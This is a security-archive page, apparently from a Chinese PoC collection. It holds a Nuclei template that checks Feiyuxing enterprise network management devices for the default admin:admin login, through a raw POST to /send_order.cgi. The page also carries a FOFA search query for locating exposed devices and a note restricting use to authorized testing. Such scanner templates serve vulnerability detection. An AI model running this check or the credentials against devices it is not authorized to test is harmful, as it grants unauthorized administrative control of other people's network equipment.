---
title: 'feiyuxing-default-login: Feiyuxing Enterprise-Level Management System - Default Login'
cve: ''
severity: 高危
type: ''
vendor: feiyuxing
product: Feiyuxing Enterprise-Level Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/feiyuxing/feiyuxing-default-login.yaml
biupoc_url: https://poc.biu.life/ti/G85QVbKToe0lVuBiKLArl3ne6Tapcup9J0L69v9EGhBhgYQkjyXwl8NFR1FH6OL3SCWIrKbIS-KPgzzCA7E6H2dsXbu8VhuxIrC3FjU2vbRpafyNKj086_gxb4g8cSJ6QA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/feiyuxing/feiyuxing-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/feiyuxing/feiyuxing-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7959
- http://www.feiyuxing.com.cn/
- https://en.ipshu.com/router-brand/Feiyuxing
- https://zhidao.baidu.com/question/936308116057894612.html
---

# feiyuxing-default-login: Feiyuxing Enterprise-Level Management System - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G85QVbKToe0lVuBiKLArl3ne6Tapcup9J0L69v9EGhBhgYQkjyXwl8NFR1FH6OL3SCWIrKbIS-KPgzzCA7E6H2dsXbu8VhuxIrC3FjU2vbRpafyNKj086_gxb4g8cSJ6QA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Feiyuxing Enterprise-Level Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Attackers can log in through admin:admin, check the system status, and configure the device.

## PoC

```yaml
id: feiyuxing-default-login

info:
  name: Feiyuxing Enterprise-Level Management System - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Attackers can log in through admin:admin, check the system status, and configure the device.
  reference:
    - https://github.com/wushigudan/poc/blob/main/%E9%A3%9E%E9%B1%BC%E6%98%9F%E9%BB%98%E8%AE%A4%E5%AF%86%E7%A0%81.py
  classification:
    cpe: cpe:2.3:h:feiyuxing:vec40g:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: feiyuxing
    product: vec40g
    fofa-query: title="飞鱼星企业级智能上网行为管理系统"
  tags: feiyuxing,default-login,iot,vuln

http:
  - raw:
      - |
        POST /send_order.cgi?parameter=login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"msg":"ok"'
          - '"type":'
        condition: and

      - type: word
        part: header
        words:
          - 'hash_key='

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d38dbaf082373fba95c711043b1fe9d6d29b5008c5215b8283aa49bc471a900b02200f60632c924c187f20a2f3d12d0622d39cd34cd0fe895c436db087cdd3025c9d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_feiyuxing-default-login-feiyuxing-enterprise-level-management-system-default-login.yaml`](../../pocs/2025/2025_feiyuxing-default-login-feiyuxing-enterprise-level-management-system-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/feiyuxing/feiyuxing-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/feiyuxing/feiyuxing-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7959
- http://www.feiyuxing.com.cn/
- https://en.ipshu.com/router-brand/Feiyuxing
- https://zhidao.baidu.com/question/936308116057894612.html
